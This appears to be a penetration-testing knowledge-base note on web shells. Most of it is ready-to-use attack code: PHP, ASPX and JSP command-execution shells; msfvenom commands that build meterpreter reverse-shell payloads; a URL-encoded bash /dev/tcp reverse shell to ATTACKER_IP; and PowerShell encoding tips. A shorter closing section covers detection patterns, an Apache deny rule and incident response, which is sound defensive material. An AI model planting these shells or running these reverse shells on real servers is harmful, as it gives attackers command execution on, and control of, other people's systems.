---
title: "Web Shells"
created: 2026-03-11
updated: 2026-12-25
type: technique
tags: [technique, exploitation, shells, web]
---

# Web Shells

A script uploaded to a web server that executes OS commands through HTTP requests. Useful when reverse shells are blocked by firewalls, or as a stepping stone to get one.

---

## How It Works

1. Find a file upload vulnerability (or writable directory)
2. Upload a script in the server's language (PHP, ASP, JSP)
3. Browse to the uploaded file
4. Pass commands via URL parameters or a form
5. The server executes them and returns the output in the response

The shell runs as the web server's user (`www-data`, `apache`, `iis apppool\defaultapppool`).

![You upload shell.php into the web root and request it with cmd=id. The web server hands it to PHP, PHP starts a system shell, and the output returns as a page.](../Attachments/figures/web-shell-request-flow.svg)

---

## PHP Web Shells

### One-liner

```php
<?php echo "<pre>" . shell_exec($_GET["cmd"]) . "</pre>"; ?>
```

Usage: `http://target/shell.php?cmd=whoami`

The `<pre>` tags preserve formatting in the browser. `shell_exec()` runs the command and returns stdout only. Add `2>&1` to the command (`%202%3E%261`) to see error messages too.

### Alternative PHP functions

| Function | Difference |
|----------|-----------|
| `shell_exec()` | Returns full output as a string |
| `exec()` | Returns only the last line of output. All lines go into the optional second argument |
| `system()` | Outputs directly, returns last line |
| `passthru()` | Outputs raw binary (good for downloading files) |
| `popen()`, `proc_open()` | Open a pipe to the process, which you read yourself |

If one function is listed in `disable_functions` in `php.ini`, try another. `php -i | grep disable_functions` or `phpinfo()` shows the list, and [[Chankro]] covers a bypass.

### PentestMonkey PHP reverse shell

Full reverse shell (not just command execution) — pre-installed on Kali at `/usr/share/webshells/php/php-reverse-shell.php`.

Edit these two lines before uploading:

```php
$ip = 'ATTACKER_IP';
$port = 4444;
```

Start a listener (`nc -lvnp 4444`), then browse to the uploaded file. It connects back immediately — no URL parameters needed.

**Linux only** — this script runs `/bin/sh`. For Windows targets, use a PowerShell or msfvenom-generated web shell instead.

---

## ASP / ASPX Web Shells (IIS / Windows)

### CMD execution (ASPX)

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<pre><%
string cmd = Request["cmd"];
if (cmd != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + cmd;
    p.StartInfo.RedirectStandardOutput = true;
    p.StartInfo.UseShellExecute = false;
    p.Start();
    Response.Write(p.StandardOutput.ReadToEnd());
}
%></pre>
```

Usage: `http://target/shell.aspx?cmd=whoami`

### Msfvenom ASPX shell

```bash
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=IP LPORT=4444 -f aspx -o shell.aspx
```

---

## JSP Web Shells (Tomcat / Java)

### Basic JSP shell

```jsp
<%@ page import="java.util.*,java.io.*"%>
<pre>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line;
    while ((line = br.readLine()) != null) out.println(line);
}
%>
</pre>
```

Usage: `http://target:8080/shell.jsp?cmd=id`

### WAR deployment (Tomcat Manager)

If you have Tomcat Manager credentials:

```bash
msfvenom -p java/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f war -o shell.war
```

Upload through `/manager/html`, then browse to `http://target:8080/shell/` to trigger.

---

## When It Doesn't Work

Tested with Apache 2.4 and PHP 8.3 on Ubuntu 24.04:

| What you see | Reason |
|--------------|--------|
| The page shows the source code | The server doesn't run this file. With the default settings `.php`, `.phtml` and `.phar` run, `.php5`, `.php.jpg` and `.txt` don't |
| `403` | A rule blocks the file or the directory. The upload worked, the place is wrong |
| `404` | The file was renamed or stored somewhere else |
| `500` | An error in the script. In PHP 8, a function from `disable_functions` ends it: `Call to undefined function shell_exec()` |
| An empty page | The command failed. Add `2>&1` to see its message |
| `cd /tmp` has no effect | Every request starts a new shell. Write `cd /tmp && ls` in one request |

---

## Upgrading to a Full Shell

A web shell is limited — no interactivity, one command at a time, output only through HTTP. Upgrade to a reverse shell as soon as possible:

```bash
# From a PHP web shell (Linux target)
http://target/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'

# From a web shell (Windows target) — URL-encoded PowerShell reverse shell
http://target/shell.aspx?cmd=powershell+-e+<base64_encoded_reverse_shell>
```

URL-encode special characters (`&` → `%26`, space → `+` or `%20`, `>` → `%3e`). The `bash -c '...'` wrapper is needed because `shell_exec()` uses `/bin/sh`.

For PowerShell, `-e` takes Base64 of the command in **UTF-16LE**, not UTF-8:

```bash
echo -n 'whoami' | iconv -t UTF-16LE | base64 -w0      # dwBoAG8AYQBtAGkA
```

Base64 can contain `+`, which a URL turns into a space, so encode it as `%2B`.

---

## Kali's Built-in Web Shells

```bash
ls /usr/share/webshells/
# asp/   aspx/   cfm/   jsp/   laudanum/   perl/   php/
```

Key files:
- `php/php-reverse-shell.php` — full reverse shell
- `php/simple-backdoor.php` — one-liner cmd execution
- `aspx/cmdasp.aspx` — ASP.NET command shell with HTML form
- `jsp/cmdjsp.jsp` — JSP command shell

---

## Detection and Mitigation

- Store uploads outside the web root, or on a path where the server never runs scripts. Rename them, and allow only known extensions and content types.
- Run the web server as its own user with no write access to its code.
- Look for new or recently changed scripts, and for code that runs commands:

```bash
find /var/www -name '*.ph*' -ctime -7 -ls
grep -rnE '(shell_exec|passthru|system|proc_open|popen)\s*\(|eval\s*\(' /var/www --include='*.ph*'
```

- Switch off scripts in the upload directory. This Apache rule refused `.php`, `.phtml` and `.php.jpg` and still served pictures and text:

```apache
<Directory /var/www/html/uploads>
    AllowOverride None
    <FilesMatch "(?i)\.(php\d*|phtml|phar|pht)">
        Require all denied
    </FilesMatch>
</Directory>
```

`AllowOverride None` matters. Otherwise an uploaded `.htaccess` can switch the rule off again. Turning only PHP off isn't enough either: the server then hands out the source code.

- Alert when the web server user starts a shell. This is technique **T1505.003** (Server Software Component: Web Shell) in MITRE ATT&CK.

### Found One: What Next?

The access log shows who used it. A web shell sent with `GET` leaves every command there:

```text
192.0.2.10 - - [25/Dec/2026:09:44:12 +0000] "GET /uploads/logo.php?cmd=pwd HTTP/1.1" 200 181
192.0.2.10 - - [25/Dec/2026:09:44:12 +0000] "POST /uploads/logo.php HTTP/1.1" 200 168
```

With `POST` only the request itself is visible, not the command. Then the pattern helps: a script that nobody linked, called by one or two addresses.

```bash
# Scripts and how many different addresses called them, rarest first
awk '$7 ~ /\.(php|phtml|phar)/ {split($7,p,"?"); if (!s[p[1] $1]++) n[p[1]]++}
     END {for (k in n) print n[k], k}' /var/log/apache2/access.log | sort -n | head
```

1. **Copy the file, the logs and the times first.** `stat` shows when it was created. Don't open it in the browser.
2. **Search the log around that time** for the request that put it there. That is the hole you have to close.
3. **Look for more.** Search by content, not by name, and check new accounts, jobs and [[systemd|services]]. A second way in is common.
4. **Restore from a known good state** and change every password the web server could read, such as the one of the database.

---

## Related Notes

- [[Linux Logging]] — how far the logs can be trusted
- [[Shells and Listeners]] — catching reverse shells, stabilisation
- [[Msfvenom]] — generating web payloads (PHP, ASPX, WAR)
- [[Chankro]] — bypassing `disable_functions`

## References

- [MITRE ATT&CK: Web Shell (T1505.003)](https://attack.mitre.org/techniques/T1505/003/)
- [PHP manual: Program execution functions](https://www.php.net/manual/en/ref.exec.php)
- [Kali Tools: webshells](https://www.kali.org/tools/webshells/)
